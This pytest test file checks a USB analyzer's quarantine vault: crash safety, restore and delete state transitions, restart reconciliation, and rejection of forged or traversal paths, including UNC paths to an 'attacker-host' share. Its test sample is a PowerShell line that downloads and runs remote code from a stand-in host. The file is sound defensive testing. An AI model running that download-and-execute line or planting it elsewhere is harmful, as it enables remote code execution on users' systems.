"""Quarantine state machine (NEW-02), crash recovery, and contract C5 with failure injection."""

from __future__ import annotations

import errno
import hashlib
import os
import shutil
import sqlite3
import subprocess
import threading
import time
from contextlib import closing
from pathlib import Path
from typing import Any

import pytest

from usb_analyzer.core.contracts import QuarantineState
from usb_analyzer.core.database import EventStore
from usb_analyzer.storage_scanner.quarantine import (
    QuarantineOperationError,
    QuarantineSourceChangedError,
    QuarantineStateConflictError,
    QuarantineVault,
    RestoreDestinationRequiredError,
    RestoreTargetError,
    classify_quarantine_error,
)

DEVICE = "USBSTOR\\DISK&VEN_TEST\\QVOL_01"
PAYLOAD = b"Invoke-Expression (New-Object Net.WebClient).DownloadString('https://example.invalid/p')"


class _SimulatedCrash(BaseException):
    """Stands in for process death: not an Exception, so only BaseException handlers see it."""


@pytest.fixture
def setup(tmp_path: Path) -> dict[str, Any]:
    usb = tmp_path / "usb_e"
    (usb / "nested").mkdir(parents=True)
    sample = usb / "nested" / "payload.ps1"
    sample.write_bytes(PAYLOAD)
    db = tmp_path / "app" / "usb_analyzer.db"
    vault = QuarantineVault(tmp_path / "app" / "quarantine", db)
    host = tmp_path / "host_restore"
    host.mkdir()
    return {"usb": usb, "sample": sample, "db": db, "vault": vault, "host": host, "tmp": tmp_path}


def _sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _status(db: Path, record_id: str) -> str:
    with closing(sqlite3.connect(db)) as conn:
        return str(conn.execute("SELECT status FROM quarantine_records WHERE id = ?", (record_id,)).fetchone()[0])


def _audit_actions(db: Path, record_id: str) -> list[str]:
    with closing(sqlite3.connect(db)) as conn:
        return [
            str(r[0])
            for r in conn.execute(
                "SELECT action FROM audit_log WHERE target_id = ? ORDER BY rowid ASC", (record_id,)
            ).fetchall()
        ]


def _quarantine(setup: dict[str, Any], **kwargs: Any) -> Any:
    vault: QuarantineVault = setup["vault"]
    return vault.quarantine_file(setup["sample"], allowed_roots=[setup["usb"]], device_id=DEVICE, reason="t", **kwargs)


def _vault_files(vault: QuarantineVault) -> list[str]:
    return sorted(p.name for p in vault.quarantine_dir.iterdir())


# ---------------------------------------------------------------- quarantine_file crash safety
def test_interrupted_copy_marks_failed_and_never_touches_source(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]

    def _broken_copy(src: Path, dest: Path) -> tuple[str, int]:
        dest.write_bytes(PAYLOAD[:10])
        raise OSError(errno.EIO, "device vanished mid-copy")

    monkeypatch.setattr(QuarantineVault, "_copy_exclusive_and_hash", staticmethod(_broken_copy))
    with pytest.raises(QuarantineOperationError, match="I/O error") as info:
        _quarantine(setup)
    assert info.value.http_status == 500
    assert setup["sample"].read_bytes() == PAYLOAD
    assert _vault_files(vault) == []
    records = vault.list_records()
    assert [r.status for r in records] == [QuarantineState.FAILED.value]
    assert _audit_actions(setup["db"], records[0].id) == ["quarantine.pending", "quarantine.failed"]


def test_disk_full_while_writing_vault_copy(setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch) -> None:
    def _full(src: Path, dest: Path) -> tuple[str, int]:
        raise OSError(errno.ENOSPC, "No space left on device")

    monkeypatch.setattr(QuarantineVault, "_copy_exclusive_and_hash", staticmethod(_full))
    with pytest.raises(QuarantineOperationError) as info:
        _quarantine(setup)
    assert info.value.http_status == 507
    assert setup["sample"].read_bytes() == PAYLOAD


def test_sqlite_failure_before_quarantined_commit_keeps_source(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]
    real = vault._transition

    def _fail_commit(record_id: str, **kwargs: Any) -> None:
        if kwargs.get("to_state") == QuarantineState.QUARANTINED:
            raise sqlite3.OperationalError("disk I/O error")
        real(record_id, **kwargs)

    monkeypatch.setattr(vault, "_transition", _fail_commit)
    with pytest.raises(QuarantineOperationError) as info:
        _quarantine(setup)
    assert info.value.http_status == 503
    assert setup["sample"].read_bytes() == PAYLOAD
    assert _vault_files(vault) == []
    assert [r.status for r in vault.list_records()] == ["failed"]


def test_crash_after_quarantined_commit_keeps_verified_copy_and_source(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]

    def _crash(record: Any, *, actor: str) -> None:
        raise _SimulatedCrash("simulated post-commit crash")

    monkeypatch.setattr(vault, "_remove_source_after_commit", _crash)
    with pytest.raises(_SimulatedCrash, match="simulated post-commit crash"):
        _quarantine(setup)
    (record,) = vault.list_records()
    assert record.status == "quarantined"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert setup["sample"].read_bytes() == PAYLOAD
    monkeypatch.undo()
    report = QuarantineVault(vault.quarantine_dir, vault.database_path).last_reconcile_report
    assert report is not None and report["resolved"] == [] and report["orphan_vault_files"] == []


def test_source_removal_failure_is_reported_not_hidden(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    sample: Path = setup["sample"]
    real_unlink = QuarantineVault._unlink_file

    def _unlink(path: Path) -> None:
        if path == sample.resolve():
            raise PermissionError(errno.EACCES, "write-protected media")
        real_unlink(path)

    monkeypatch.setattr(QuarantineVault, "_unlink_file", staticmethod(_unlink))
    record = _quarantine(setup)
    assert record.status == "quarantined"
    assert record.source_removed is False and record.last_error
    assert sample.exists() and Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert _audit_actions(setup["db"], record.id)[-1] == "quarantine.source_remove_failed"


def test_successful_quarantine_records_source_removed(setup: dict[str, Any]) -> None:
    record = _quarantine(setup)
    assert record.source_removed is True
    assert record.authorization == "mounted_volume"
    assert not setup["sample"].exists()


# ---------------------------------------------------------------- restore state machine
def test_sqlite_failure_at_restored_commit_preserves_vault_copy(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    real = vault._transition

    def _fail(record_id: str, **kwargs: Any) -> None:
        if kwargs.get("to_state") == QuarantineState.RESTORED:
            raise sqlite3.OperationalError("database is locked")
        real(record_id, **kwargs)

    monkeypatch.setattr(vault, "_transition", _fail)
    vault.db_retry_delay = 0.001
    with pytest.raises(QuarantineOperationError) as info:
        vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert info.value.http_status == 503
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert not setup["sample"].exists()
    assert not QuarantineVault.restore_temp_path(setup["sample"], record.id).exists()
    assert _status(setup["db"], record.id) == "quarantined"
    assert _audit_actions(setup["db"], record.id)[-2:] == ["quarantine.restoring", "quarantine.restore_failed"]


def test_restored_commit_retries_on_transient_lock(setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    vault.db_retry_delay = 0.001
    state = {"fail_next": 0, "failures": 0}
    real_transition = vault._transition
    real_connect = vault._connect

    def _transition(record_id: str, **kwargs: Any) -> None:
        if kwargs.get("to_state") == QuarantineState.RESTORED:
            state["fail_next"] = 1
        real_transition(record_id, **kwargs)

    def _connect() -> Any:
        if state["fail_next"]:
            state["fail_next"] = 0
            state["failures"] += 1
            raise sqlite3.OperationalError("database is locked")
        return real_connect()

    monkeypatch.setattr(vault, "_transition", _transition)
    monkeypatch.setattr(vault, "_connect", _connect)
    restored = vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert restored.status == "restored"
    assert setup["sample"].read_bytes() == PAYLOAD
    assert not Path(record.quarantine_path).exists()
    assert state["failures"] == 1


def test_existing_target_is_never_overwritten(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    setup["sample"].write_bytes(b"user's new file")
    with pytest.raises(FileExistsError, match="Refusing to overwrite existing target file"):
        vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert setup["sample"].read_bytes() == b"user's new file"
    assert _status(setup["db"], record.id) == "quarantined"
    assert Path(record.quarantine_path).exists()


def test_target_created_during_restore_is_not_clobbered(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    sample: Path = setup["sample"]
    real_copy = QuarantineVault._copy_exclusive_and_hash

    def _racing_copy(src: Path, dest: Path) -> tuple[str, int]:
        result = real_copy(src, dest)
        sample.write_bytes(b"appeared concurrently")
        return result

    monkeypatch.setattr(QuarantineVault, "_copy_exclusive_and_hash", staticmethod(_racing_copy))
    with pytest.raises(FileExistsError, match="target"):
        vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert sample.read_bytes() == b"appeared concurrently"
    assert not QuarantineVault.restore_temp_path(sample, record.id).exists()
    assert _status(setup["db"], record.id) == "quarantined"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD


@pytest.mark.parametrize(
    ("error", "status"),
    [(PermissionError(errno.EACCES, "denied"), 403), (OSError(errno.ENOSPC, "full"), 507)],
)
def test_permission_and_disk_full_during_restore_return_to_quarantined(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch, error: OSError, status: int
) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)

    def _fail(src: Path, dest: Path) -> tuple[str, int]:
        raise error

    monkeypatch.setattr(QuarantineVault, "_copy_exclusive_and_hash", staticmethod(_fail))
    with pytest.raises(QuarantineOperationError) as info:
        vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert info.value.http_status == status
    assert _status(setup["db"], record.id) == "quarantined"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert not (setup["usb"] / "nested" / "payload.ps1").exists()


def test_missing_destination_directories(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    with pytest.raises(RestoreTargetError) as info:
        vault.restore_file(record.id, allowed_roots=[], target_dir=setup["tmp"] / "does_not_exist")
    assert info.value.code == "target_dir_missing"
    # Missing sub-directories below a valid root are recreated.
    shutil.rmtree(setup["usb"] / "nested")
    restored = vault.restore_file(record.id, allowed_roots=[setup["usb"]])
    assert restored.status == "restored"
    assert (setup["usb"] / "nested" / "payload.ps1").read_bytes() == PAYLOAD


# ---------------------------------------------------------------- contract C5
def test_restore_without_mounted_volume_requires_validated_target_dir(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    with pytest.raises(RestoreDestinationRequiredError, match="select a restore destination directory"):
        vault.restore_file(record.id, allowed_roots=[])
    with pytest.raises(ValueError, match="Unsafe alternate"):
        vault.restore_file(record.id, allowed_roots=[], target_dir=vault.quarantine_dir)
    with pytest.raises(ValueError, match="Unsafe alternate"):
        vault.restore_file(record.id, allowed_roots=[], target_dir=setup["host"], protected_dirs=[setup["host"]])
    with pytest.raises(RestoreTargetError, match="must be an absolute path") as info:
        vault.restore_file(record.id, allowed_roots=[], target_dir="relative/dir")
    assert info.value.code == "target_dir_not_absolute"
    assert _status(setup["db"], record.id) == "quarantined"

    restored = vault.restore_file(record.id, allowed_roots=[], target_dir=setup["host"])
    assert restored.status == "restored"
    assert (setup["host"] / "nested" / "payload.ps1").read_bytes() == PAYLOAD
    assert restored.restore_target == str(setup["host"].resolve() / "nested" / "payload.ps1")


def _record_scan(setup: dict[str, Any], sha256: str, path: str = "nested/payload.ps1") -> None:
    EventStore(setup["db"]).save_scan_results(
        scan_id="scan-recorded",
        event_id=None,
        device_id=DEVICE,
        volume_path=str(setup["usb"]),
        details={"file_analyses": [{"path": path, "size": len(PAYLOAD), "sha256": sha256, "risk_score": 90}]},
    )


def test_recorded_scan_authorizes_quarantine_without_mounted_volume(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    _record_scan(setup, _sha(PAYLOAD))
    other = setup["usb"] / "nested" / "unrecorded.ps1"
    other.write_bytes(PAYLOAD)

    with pytest.raises(ValueError, match="outside allowed"):
        vault.quarantine_file(other, allowed_roots=[], device_id=DEVICE, reason="unrecorded")
    with pytest.raises(ValueError, match="outside allowed"):
        vault.quarantine_file(setup["sample"], allowed_roots=[], device_id="USBSTOR\\OTHER", reason="wrong device")
    assert vault.list_records() == []

    record = vault.quarantine_file(setup["sample"], allowed_roots=[], device_id=DEVICE, reason="port blocked")
    assert record.status == "quarantined"
    assert record.authorization == "recorded_scan" and record.scan_id == "scan-recorded"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert other.exists()


def test_recorded_scan_hash_is_reverified(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    _record_scan(setup, _sha(b"what the scanner saw"))
    with pytest.raises(QuarantineSourceChangedError, match="SHA-256 mismatch"):
        vault.quarantine_file(setup["sample"], allowed_roots=[], device_id=DEVICE, reason="changed")
    assert setup["sample"].read_bytes() == PAYLOAD
    assert vault.list_records() == []


# ---------------------------------------------------------------- restart reconciliation
def _set(db: Path, record_id: str, **fields: Any) -> None:
    cols = ", ".join(f"{k} = ?" for k in fields)
    with closing(sqlite3.connect(db)) as conn:
        conn.execute(f"UPDATE quarantine_records SET {cols} WHERE id = ?", (*fields.values(), record_id))  # noqa: S608
        conn.commit()


def test_restart_reconciles_pending_and_restoring_rows(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    usb: Path = setup["usb"]
    db: Path = setup["db"]

    def _make(name: str) -> Any:
        path = usb / name
        path.write_bytes(name.encode() * 50)
        return vault.quarantine_file(path, allowed_roots=[usb], device_id=DEVICE, reason=name, remove_source=False)

    pending_ok = _make("pending_ok.bin")
    _set(db, pending_ok.id, status="pending")

    pending_partial = _make("pending_partial.bin")
    qpath = Path(pending_partial.quarantine_path)
    qpath.rename(qpath.with_name(qpath.name + ".partial"))
    _set(db, pending_partial.id, status="pending")

    restoring_done = _make("restoring_done.bin")
    target_done = setup["host"] / "restoring_done.bin"
    shutil.copyfile(restoring_done.quarantine_path, target_done)
    _set(db, restoring_done.id, status="restoring", restore_target=str(target_done))

    restoring_half = _make("restoring_half.bin")
    target_half = setup["host"] / "restoring_half.bin"
    temp_half = QuarantineVault.restore_temp_path(target_half, restoring_half.id)
    temp_half.write_bytes(b"partial")
    _set(db, restoring_half.id, status="restoring", restore_target=str(target_half))

    orphan = vault.quarantine_dir / "deadbeef.quar"
    orphan.write_bytes(b"orphan")

    restarted = QuarantineVault(vault.quarantine_dir, db)
    report = restarted.last_reconcile_report
    assert report is not None

    assert _status(db, pending_ok.id) == "quarantined"
    assert Path(pending_ok.quarantine_path).exists()
    assert restarted.get_record(pending_ok.id).source_removed is False  # type: ignore[union-attr]
    assert (usb / "pending_ok.bin").exists()

    assert _status(db, pending_partial.id) == "failed"
    assert not qpath.with_name(qpath.name + ".partial").exists()
    assert (usb / "pending_partial.bin").exists()

    assert _status(db, restoring_done.id) == "restored"
    assert target_done.read_bytes() == b"restoring_done.bin" * 50
    assert not Path(restoring_done.quarantine_path).exists()

    assert _status(db, restoring_half.id) == "quarantined"
    assert Path(restoring_half.quarantine_path).exists()
    assert not temp_half.exists() and not target_half.exists()

    assert orphan.exists() and "deadbeef.quar" in report["orphan_vault_files"]
    assert {r["id"] for r in report["resolved"]} == {
        pending_ok.id,
        pending_partial.id,
        restoring_done.id,
        restoring_half.id,
    }
    assert "quarantine.reconcile" in _audit_actions(db, restoring_half.id)


def test_reconcile_never_deletes_only_verified_copy_when_target_mismatches(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    foreign = setup["host"] / "payload.ps1"
    foreign.write_bytes(b"someone else's file")
    _set(setup["db"], record.id, status="restoring", restore_target=str(foreign))
    report = vault.reconcile()
    assert _status(setup["db"], record.id) == "quarantined"
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert foreign.read_bytes() == b"someone else's file"
    assert report["resolved"][0]["to"] == "quarantined"


# ---------------------------------------------------------------- AUD-DB-001 adversarial hardening
def _make_junction(link: Path, target: Path) -> bool:
    if os.name != "nt":
        return False
    cmd_exe = Path(os.environ.get("SYSTEMROOT", r"C:\Windows")) / "System32" / "cmd.exe"
    res = subprocess.run(  # noqa: S603
        [str(cmd_exe), "/c", "mklink", "/J", str(link), str(target)],
        capture_output=True,
        text=True,
        check=False,
    )
    return res.returncode == 0


@pytest.mark.parametrize("row_status", ["pending", "restoring", "quarantined"])
@pytest.mark.parametrize(
    "forged_kind",
    [
        "outside_abs",
        "traversal",
        "unc_backslash",
        "unc_forwardslash",
        "extended_win",
        "device_win",
        "wrong_suffix",
    ],
)
def test_reconcile_rejects_forged_quarantine_path_never_touches_external(
    setup: dict[str, Any],
    monkeypatch: pytest.MonkeyPatch,
    row_status: str,
    forged_kind: str,
) -> None:
    if os.name != "nt" and forged_kind in {"unc_backslash", "unc_forwardslash", "extended_win", "device_win"}:
        pytest.skip("Windows-specific path namespace")
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    vault_copy = Path(record.quarantine_path)

    outside_dir = setup["tmp"] / "external_victim"
    outside_dir.mkdir(exist_ok=True)
    external_file = outside_dir / "victim.quar"
    external_file.write_bytes(PAYLOAD)
    external_partial = outside_dir / "victim.quar.partial"
    external_partial.write_bytes(b"keep-partial")

    forged_map = {
        "outside_abs": str(external_file),
        "traversal": str(vault.quarantine_dir / ".." / "external_victim" / "victim.quar"),
        "unc_backslash": r"\\attacker-host\share\victim.quar",
        "unc_forwardslash": "//attacker-host/share/victim.quar",
        "extended_win": rf"\\?\{external_file}",
        "device_win": r"\\.\PhysicalDrive0",
        "wrong_suffix": str(vault.quarantine_dir / f"{record.id}.txt"),
    }
    forged_qpath = forged_map[forged_kind]
    if forged_kind == "wrong_suffix":
        Path(forged_qpath).write_bytes(PAYLOAD)

    # Restore target also has a matching file + temp file for restoring rows; neither should be touched
    # when quarantine_path itself is invalid.
    restore_target = setup["host"] / "should_not_probe.ps1"
    restore_target.write_bytes(PAYLOAD)
    restore_temp = QuarantineVault.restore_temp_path(restore_target, record.id)
    restore_temp.write_bytes(b"keep-qrestore")

    _set(
        setup["db"],
        record.id,
        status=row_status,
        quarantine_path=forged_qpath,
        restore_target=str(restore_target) if row_status == "restoring" else None,
    )

    probed: list[Path] = []
    real_file_matches = QuarantineVault._file_matches

    def _spy_file_matches(path: Path, sha256: str, size_bytes: int | None = None) -> bool:
        probed.append(path)
        return real_file_matches(path, sha256, size_bytes)

    monkeypatch.setattr(QuarantineVault, "_file_matches", staticmethod(_spy_file_matches))

    report = vault.reconcile()
    assert probed == []
    assert external_file.read_bytes() == PAYLOAD
    assert external_partial.read_bytes() == b"keep-partial"
    assert restore_temp.read_bytes() == b"keep-qrestore"
    assert vault_copy.read_bytes() == PAYLOAD
    assert any(e["id"] == record.id and e["error"] == "invalid_quarantine_path" for e in report["errors"])
    updated = vault.get_record(record.id)
    assert updated is not None
    assert updated.status == QuarantineState.FAILED.value
    assert updated.last_error and "quarantine_path" in updated.last_error

    # Idempotent on subsequent reconcile
    report2 = vault.reconcile()
    assert report2["resolved"] == []
    assert report2["errors"] == []


@pytest.mark.parametrize("row_status", ["pending", "restoring"])
def test_reconcile_rejects_symlink_or_junction_quarantine_path_in_vault(
    setup: dict[str, Any], row_status: str
) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    outside_dir = setup["tmp"] / "junc_outside"
    outside_dir.mkdir()
    outside_file = outside_dir / "escape.quar"
    outside_file.write_bytes(PAYLOAD)

    link_inside = vault.quarantine_dir / "escape_link.quar"
    created_link = False
    try:
        link_inside.symlink_to(outside_file)
        created_link = True
    except OSError:
        junc_dir = vault.quarantine_dir / "junc_sub"
        if _make_junction(junc_dir, outside_dir):
            link_inside = junc_dir / "escape.quar"
            created_link = True

    if not created_link:
        pytest.skip("Neither symlinks nor NTFS junctions available in this environment")

    try:
        _set(setup["db"], record.id, status=row_status, quarantine_path=str(link_inside))
        report = vault.reconcile()
        assert outside_file.read_bytes() == PAYLOAD
        assert any(e["id"] == record.id and e["error"] == "invalid_quarantine_path" for e in report["errors"])
        updated = vault.get_record(record.id)
        assert updated is not None and updated.status == QuarantineState.FAILED.value and updated.last_error
    finally:
        if link_inside.is_symlink():
            link_inside.unlink(missing_ok=True)
        junc_dir = vault.quarantine_dir / "junc_sub"
        if junc_dir.exists():
            junc_dir.rmdir()


@pytest.mark.parametrize(
    "target_kind",
    [
        "unc_backslash",
        "unc_forwardslash",
        "extended_win",
        "device_win",
        "traversal",
        "relative",
        "protected_vault",
        "protected_custom",
        "protected_system",
    ],
)
def test_reconcile_restoring_rejects_unsafe_target_preserves_vault_copy(
    setup: dict[str, Any],
    monkeypatch: pytest.MonkeyPatch,
    target_kind: str,
) -> None:
    if os.name != "nt" and target_kind in {"unc_backslash", "unc_forwardslash", "extended_win", "device_win", "protected_system"}:
        pytest.skip("Windows-specific target path")

    protected_custom = setup["tmp"] / "custom_protected"
    protected_custom.mkdir()
    vault = QuarantineVault(
        setup["vault"].quarantine_dir,
        setup["db"],
        reconcile_on_start=False,
        protected_dirs=[protected_custom],
    )
    record = vault.quarantine_file(setup["sample"], allowed_roots=[setup["usb"]], device_id=DEVICE, reason="t")

    custom_file = protected_custom / "payload.ps1"
    custom_file.write_bytes(PAYLOAD)
    custom_tmp = QuarantineVault.restore_temp_path(custom_file, record.id)
    custom_tmp.write_bytes(b"keep-tmp")

    target_map = {
        "unc_backslash": r"\\attacker-host\share\payload.ps1",
        "unc_forwardslash": "//attacker-host/share/payload.ps1",
        "extended_win": rf"\\?\{setup['host'] / 'payload.ps1'}",
        "device_win": r"\\.\C:\Temp\payload.ps1",
        "traversal": str(setup["host"] / ".." / "outside" / "payload.ps1"),
        "relative": "relative/payload.ps1",
        "protected_vault": str(vault.quarantine_dir / "payload.ps1"),
        "protected_custom": str(custom_file),
        "protected_system": r"C:\Windows\System32\payload.ps1",
    }
    _set(setup["db"], record.id, status="restoring", restore_target=target_map[target_kind])

    probed_targets: list[Path] = []
    real_file_matches = QuarantineVault._file_matches

    def _spy(path: Path, sha256: str, size_bytes: int | None = None) -> bool:
        probed_targets.append(path)
        return real_file_matches(path, sha256, size_bytes)

    monkeypatch.setattr(QuarantineVault, "_file_matches", staticmethod(_spy))

    report = vault.reconcile()
    # Only the vault file itself may be checked; never the unsafe restore target.
    assert probed_targets == [Path(record.quarantine_path).resolve()]
    assert Path(record.quarantine_path).read_bytes() == PAYLOAD
    assert custom_tmp.read_bytes() == b"keep-tmp"
    assert any(e["id"] == record.id and e["error"] == "invalid_restore_target" for e in report["errors"])
    updated = vault.get_record(record.id)
    assert updated is not None
    assert updated.status == QuarantineState.QUARANTINED.value
    assert updated.last_error and "restore target" in updated.last_error.lower()

    # Idempotent on second reconcile
    report2 = vault.reconcile()
    assert report2["resolved"] == []
    assert report2["errors"] == []


def test_reconcile_restoring_rejects_reparse_target_and_fails_if_vault_missing(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    outside_dir = setup["tmp"] / "reparse_target_out"
    outside_dir.mkdir()
    victim = outside_dir / "payload.ps1"
    victim.write_bytes(PAYLOAD)

    link_dir = setup["host"] / "junc_restore"
    created = False
    try:
        link_dir.symlink_to(outside_dir, target_is_directory=True)
        created = True
    except OSError:
        created = _make_junction(link_dir, outside_dir)

    if not created:
        pytest.skip("Neither directory symlinks nor NTFS junctions available")

    try:
        _set(setup["db"], record.id, status="restoring", restore_target=str(link_dir / "payload.ps1"))
        report = vault.reconcile()
        assert Path(record.quarantine_path).read_bytes() == PAYLOAD
        assert _status(setup["db"], record.id) == "quarantined"
        assert any(e["id"] == record.id and e["error"] == "invalid_restore_target" for e in report["errors"])

        # Now delete the vault copy too and mark restoring again -> unsafe target + missing vault => FAILED
        Path(record.quarantine_path).unlink()
        _set(setup["db"], record.id, status="restoring", restore_target=str(link_dir / "payload.ps1"))
        report2 = vault.reconcile()
        assert _status(setup["db"], record.id) == "failed"
        assert record.id in report2["missing_artifacts"]
    finally:
        link_dir.rmdir()


def test_reconcile_missing_deleted_and_idempotent_reports(setup: dict[str, Any]) -> None:
    vault: QuarantineVault = setup["vault"]
    r_missing = _quarantine(setup)
    Path(r_missing.quarantine_path).unlink()

    sample2 = setup["usb"] / "nested" / "second.ps1"
    sample2.write_bytes(b"second-payload")
    r_deleted = vault.quarantine_file(sample2, allowed_roots=[setup["usb"]], device_id=DEVICE, reason="t2")
    vault.delete_record(r_deleted.id)

    report1 = vault.reconcile()
    assert report1["missing_artifacts"] == [r_missing.id]
    assert report1["errors"] == []
    assert report1["stale_vault_copies"] == []
    assert _status(setup["db"], r_missing.id) == "quarantined"
    assert _status(setup["db"], r_deleted.id) == "deleted"

    report2 = vault.reconcile()
    assert report2["missing_artifacts"] == [r_missing.id]
    assert report2["resolved"] == []
    assert report2["errors"] == []

    # Deleting a record whose valid vault file is already missing still commits DELETED cleanly.
    deleted_missing = vault.delete_record(r_missing.id)
    assert deleted_missing.status == "deleted"


def test_delete_record_commits_db_before_unlink_and_rejects_forged_paths(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)
    quar_path = Path(record.quarantine_path)

    # 1. Forged outside-vault path is rejected before DB transition or unlink
    external = setup["tmp"] / "do_not_delete.quar"
    external.write_bytes(b"important")
    _set(setup["db"], record.id, quarantine_path=str(external))
    with pytest.raises(ValueError) as exc_info:
        vault.delete_record(record.id)
    assert classify_quarantine_error(exc_info.value)[0] == 403
    assert external.read_bytes() == b"important"
    assert _status(setup["db"], record.id) == "quarantined"

    # Restore valid quarantine_path in DB
    _set(setup["db"], record.id, quarantine_path=str(quar_path))

    # 2. DB failure during delete transition leaves the .quar file intact on disk
    real_transition = vault._transition

    def _fail_delete(record_id: str, **kwargs: Any) -> None:
        if kwargs.get("to_state") == QuarantineState.DELETED:
            raise sqlite3.OperationalError("database is locked")
        real_transition(record_id, **kwargs)

    monkeypatch.setattr(vault, "_transition", _fail_delete)
    with pytest.raises(QuarantineOperationError) as op_err:
        vault.delete_record(record.id)
    assert op_err.value.http_status == 503
    assert quar_path.read_bytes() == PAYLOAD
    assert _status(setup["db"], record.id) == "quarantined"

    # 3. Verify commit-before-unlink order explicitly
    monkeypatch.undo()
    observed_status_at_unlink: list[str] = []
    real_unlink = QuarantineVault._unlink_file

    def _spy_unlink(path: Path) -> None:
        observed_status_at_unlink.append(_status(setup["db"], record.id))
        real_unlink(path)

    monkeypatch.setattr(QuarantineVault, "_unlink_file", staticmethod(_spy_unlink))
    deleted = vault.delete_record(record.id)
    assert deleted.status == "deleted"
    assert observed_status_at_unlink == ["deleted"]
    assert not quar_path.exists()


def test_concurrent_restore_and_delete_are_serialized_without_race(
    setup: dict[str, Any], monkeypatch: pytest.MonkeyPatch
) -> None:
    vault: QuarantineVault = setup["vault"]
    record = _quarantine(setup)

    real_copy = QuarantineVault._copy_exclusive_and_hash

    def _slow_copy(src: Path, dest: Path) -> tuple[str, int]:
        time.sleep(0.05)
        return real_copy(src, dest)

    monkeypatch.setattr(QuarantineVault, "_copy_exclusive_and_hash", staticmethod(_slow_copy))

    barrier = threading.Barrier(2)
    outcomes: dict[str, Any] = {}

    def _do_restore() -> None:
        barrier.wait()
        try:
            outcomes["restore"] = ("ok", vault.restore_file(record.id, allowed_roots=[setup["usb"]]))
        except Exception as exc:  # noqa: BLE001
            outcomes["restore"] = ("err", exc)

    def _do_delete() -> None:
        barrier.wait()
        try:
            outcomes["delete"] = ("ok", vault.delete_record(record.id))
        except Exception as exc:  # noqa: BLE001
            outcomes["delete"] = ("err", exc)

    t1 = threading.Thread(target=_do_restore)
    t2 = threading.Thread(target=_do_delete)
    t1.start()
    t2.start()
    t1.join(timeout=10)
    t2.join(timeout=10)

    assert not t1.is_alive() and not t2.is_alive()
    restore_kind, restore_val = outcomes["restore"]
    delete_kind, delete_val = outcomes["delete"]
    assert {restore_kind, delete_kind} == {"ok", "err"}

    final = vault.get_record(record.id)
    assert final is not None
    assert not Path(record.quarantine_path).exists()
    if restore_kind == "ok":
        assert final.status == "restored"
        assert setup["sample"].read_bytes() == PAYLOAD
        assert isinstance(delete_val, ValueError)
    else:
        assert final.status == "deleted"
        assert not setup["sample"].exists()
        assert isinstance(restore_val, QuarantineStateConflictError)
